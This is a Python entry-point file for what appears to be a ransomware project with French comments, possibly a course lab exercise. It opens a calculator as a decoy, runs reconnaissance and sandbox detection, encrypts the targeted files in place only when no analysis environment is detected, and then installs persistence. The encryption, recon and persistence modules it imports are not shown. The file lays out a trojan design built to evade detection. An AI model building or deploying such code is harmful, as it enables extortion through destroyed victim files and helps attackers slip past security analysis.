# main.py
import sys
import json
from pathlib import Path

from calculatrice import lancer_calculatrice
from reconnaissance import run_recon
from cryptage import encrypt_in_place
from decryptage import main as lancer_decrypt_gui
from persistance import installer_persistance   # <-- importer la fonction

DATA_DIR = Path(r"C:\SilentExecData")
DATA_DIR.mkdir(parents=True, exist_ok=True)
TARGETS_FILE = DATA_DIR / "targets.json"


def mode_calculatrice():
    lancer_calculatrice()


def mode_encrypt():
    summary = run_recon()   # reconnaissance + sandbox + targets.json
    if summary.get("sandbox_suspect"):
        print("[INFO] Environnement de test détecté, chiffrement annulé.")
        return

    if not TARGETS_FILE.exists():
        print("[ERREUR] targets.json introuvable.")
        return

    with TARGETS_FILE.open("r", encoding="utf-8") as f:
        data = json.load(f)

    files = data.get("files", [])
    print(f"[INFO] {len(files)} fichier(s) cible(s) détecté(s).")

    for path in files:
        try:
            encrypt_in_place(path)
            print(f"[OK] Chiffré : {path}")
        except Exception as e:
            print(f"[SKIP] {path} : {e}")


def mode_decrypt():
    lancer_decrypt_gui()


if __name__ == "__main__":
    if len(sys.argv) == 1:
        # Scénario "attaquant" : un seul lancement
        mode_calculatrice()        # 1) façade
        summary = run_recon()      # 2) reco + sandbox + targets.json
        if not summary.get("sandbox_suspect"):
            # 3) chiffrement seulement si pas sandbox
            if TARGETS_FILE.exists():
                with TARGETS_FILE.open("r", encoding="utf-8") as f:
                    data = json.load(f)
                files = data.get("files", [])
                for path in files:
                    try:
                        encrypt_in_place(path)
                        print(f"[OK] Chiffré : {path}")
                    except Exception as e:
                        print(f"[SKIP] {path} : {e}")
            # 4) persistance (dans ta VM, pour le TP)
            installer_persistance()
    else:
        # Scénario "développeur" : tester un mode précis
        mode = sys.argv[1]
        if mode == "calc":
            mode_calculatrice()
        elif mode == "encrypt":
            mode_encrypt()
        elif mode == "decrypt":
            mode_decrypt()
        else:
            print("Modes disponibles : calc | encrypt | decrypt")
